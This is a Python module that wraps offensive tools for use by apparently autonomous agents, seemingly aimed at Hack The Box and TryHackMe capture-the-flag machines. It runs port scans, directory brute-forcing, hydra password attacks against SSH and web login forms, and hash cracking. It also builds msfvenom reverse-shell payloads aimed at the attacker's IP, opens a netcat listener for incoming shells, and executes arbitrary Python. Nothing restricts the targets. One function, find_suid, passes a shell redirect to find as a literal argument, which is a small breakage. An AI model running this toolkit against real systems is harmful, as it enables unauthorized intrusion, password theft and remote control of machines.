"""
tool_runner.py — async subprocess wrapper for all hacking tools.

Each function runs a tool, captures output, and returns
a plain string the agents can read and reason about.
"""

import asyncio
import re
import socket
import subprocess
from typing import Optional
from rich.console import Console

console = Console()


async def _run(cmd: list[str], timeout: int = 300, input_data: Optional[str] = None) -> str:
    """Generic async subprocess runner. Returns combined stdout+stderr."""
    console.print(f"[dim]$ {' '.join(cmd)}[/dim]")
    try:
        proc = await asyncio.create_subprocess_exec(
            *cmd,
            stdout=asyncio.subprocess.PIPE,
            stderr=asyncio.subprocess.PIPE,
            stdin=asyncio.subprocess.PIPE if input_data else None,
        )
        stdin_bytes = input_data.encode() if input_data else None
        stdout, stderr = await asyncio.wait_for(
            proc.communicate(input=stdin_bytes),
            timeout=timeout,
        )
        out = stdout.decode(errors="replace") + stderr.decode(errors="replace")
        return out.strip()
    except asyncio.TimeoutError:
        proc.kill()
        return f"[TIMEOUT after {timeout}s]"
    except FileNotFoundError:
        return f"[TOOL NOT FOUND: {cmd[0]}]"
    except Exception as e:
        return f"[ERROR: {e}]"


def get_lhost(interface: str = "tun0") -> str:
    """Detect our VPN IP from tun0."""
    try:
        result = subprocess.run(
            ["ip", "-4", "addr", "show", interface],
            capture_output=True, text=True, timeout=5,
        )
        match = re.search(r"inet (\d+\.\d+\.\d+\.\d+)", result.stdout)
        if match:
            return match.group(1)
    except Exception:
        pass
    return "10.10.14.1"  # fallback — user must override in config


# ─── RECON TOOLS ──────────────────────────────────────────────────────────────

async def nmap_full(target: str, timeout: int = 600) -> str:
    """Full TCP SYN scan + service/version + default scripts."""
    return await _run(
        ["nmap", "-sV", "-sC", "-p-", "--open", "-T4", "-oN", f"/tmp/nmap_{target}.txt", target],
        timeout=timeout,
    )

async def nmap_quick(target: str, timeout: int = 120) -> str:
    """Quick top-1000 ports scan to get fast initial results."""
    return await _run(
        ["nmap", "-sV", "-sC", "--open", "-T4", target],
        timeout=timeout,
    )

async def nmap_udp(target: str, timeout: int = 300) -> str:
    """UDP scan top 200 ports."""
    return await _run(
        ["nmap", "-sU", "--top-ports", "200", "-T4", target],
        timeout=timeout,
    )

async def gobuster_dir(target_url: str, wordlist: str = "/usr/share/wordlists/dirb/common.txt", timeout: int = 300) -> str:
    return await _run(
        ["gobuster", "dir", "-u", target_url, "-w", wordlist,
         "-t", "50", "-q", "--no-error", "-x", "php,html,txt,bak,old,zip"],
        timeout=timeout,
    )

async def gobuster_vhost(target_url: str, domain: str, wordlist: str = "/usr/share/wordlists/seclists/Discovery/DNS/subdomains-top1million-5000.txt", timeout: int = 300) -> str:
    return await _run(
        ["gobuster", "vhost", "-u", target_url, "-w", wordlist,
         "--append-domain", "-t", "40", "-q"],
        timeout=timeout,
    )

async def ffuf_dir(target_url: str, wordlist: str = "/usr/share/wordlists/seclists/Discovery/Web-Content/raft-medium-words.txt", timeout: int = 300) -> str:
    return await _run(
        ["ffuf", "-u", f"{target_url}/FUZZ", "-w", wordlist,
         "-t", "50", "-mc", "200,301,302,403", "-s"],
        timeout=timeout,
    )

async def whatweb(target_url: str, timeout: int = 60) -> str:
    return await _run(["whatweb", "-a", "3", target_url], timeout=timeout)

async def nikto(target_url: str, timeout: int = 300) -> str:
    return await _run(["nikto", "-h", target_url, "-nointeractive"], timeout=timeout)

async def curl_get(url: str, timeout: int = 30, extra_args: list[str] = None) -> str:
    cmd = ["curl", "-s", "-L", "--max-time", "20", url]
    if extra_args:
        cmd.extend(extra_args)
    return await _run(cmd, timeout=timeout)

async def searchsploit(query: str, timeout: int = 30) -> str:
    return await _run(["searchsploit", "--json", query], timeout=timeout)

async def searchsploit_copy(exploit_id: str, dest: str = "/tmp/exploit", timeout: int = 15) -> str:
    return await _run(["searchsploit", "-m", exploit_id, "-o", dest], timeout=timeout)


# ─── CREDENTIAL ATTACKS ───────────────────────────────────────────────────────

async def hydra_ssh(target: str, user: str, wordlist: str, timeout: int = 300) -> str:
    return await _run(
        ["hydra", "-l", user, "-P", wordlist, f"ssh://{target}", "-t", "4", "-q"],
        timeout=timeout,
    )

async def hydra_http_form(target: str, user: str, wordlist: str, form_path: str, form_data: str, timeout: int = 300) -> str:
    return await _run(
        ["hydra", "-l", user, "-P", wordlist, target,
         "http-post-form", f"{form_path}:{form_data}:F=incorrect", "-t", "16", "-q"],
        timeout=timeout,
    )

async def john_crack(hash_file: str, wordlist: str = "/usr/share/wordlists/rockyou.txt", timeout: int = 300) -> str:
    return await _run(["john", hash_file, f"--wordlist={wordlist}", "--format=auto"], timeout=timeout)

async def john_show(hash_file: str, timeout: int = 30) -> str:
    return await _run(["john", "--show", hash_file], timeout=timeout)

async def hashcat_crack(hash_val: str, hash_mode: int, wordlist: str = "/usr/share/wordlists/rockyou.txt", timeout: int = 600) -> str:
    hash_file = "/tmp/hash_to_crack.txt"
    with open(hash_file, "w") as f:
        f.write(hash_val + "\n")
    return await _run(
        ["hashcat", "-m", str(hash_mode), hash_file, wordlist, "--force", "-O", "--quiet"],
        timeout=timeout,
    )


# ─── EXPLOIT TOOLS ────────────────────────────────────────────────────────────

async def msfconsole_run(rc_script: str, timeout: int = 300) -> str:
    """Run a Metasploit resource script and return output."""
    return await _run(
        ["msfconsole", "-q", "-r", rc_script, "-x", "exit"],
        timeout=timeout,
    )

async def msfvenom_payload(lhost: str, lport: int, payload: str, output: str, fmt: str = "elf", timeout: int = 60) -> str:
    return await _run(
        ["msfvenom", "-p", payload,
         f"LHOST={lhost}", f"LPORT={lport}",
         "-f", fmt, "-o", output],
        timeout=timeout,
    )

async def nc_listen(lport: int, timeout: int = 60) -> str:
    """Start a netcat listener and return whatever connects (for quick shells)."""
    return await _run(["nc", "-lvnp", str(lport)], timeout=timeout)

async def python3_exec(script: str, timeout: int = 60) -> str:
    """Execute an arbitrary python3 one-liner or script path."""
    return await _run(["python3", "-c", script], timeout=timeout)

async def curl_upload(url: str, file_path: str, field: str = "file", timeout: int = 60) -> str:
    return await _run(
        ["curl", "-s", "-F", f"{field}=@{file_path}", url],
        timeout=timeout,
    )


# ─── POST-EXPLOITATION ────────────────────────────────────────────────────────

async def run_linpeas(shell_cmd: str, timeout: int = 300) -> str:
    """Run linpeas via a shell command (assumes we already have a shell)."""
    return await _run(["bash", "-c", shell_cmd], timeout=timeout)

async def find_flags(path: str = "/", flag_pattern: str = r"(THM|HTB)\{[^}]+\}", timeout: int = 60) -> str:
    """Search filesystem for flag-pattern files."""
    return await _run(
        ["grep", "-r", "--include=*.txt", "-l", "-E", flag_pattern, path],
        timeout=timeout,
    )

async def cat_file(path: str, timeout: int = 10) -> str:
    return await _run(["cat", path], timeout=timeout)

async def find_suid(timeout: int = 60) -> str:
    return await _run(
        ["find", "/", "-perm", "-4000", "-type", "f", "2>/dev/null"],
        timeout=timeout,
    )

async def sudo_l(shell_cmd: str, timeout: int = 30) -> str:
    """Check sudo rights via a shell we already have."""
    return await _run(["bash", "-c", shell_cmd], timeout=timeout)
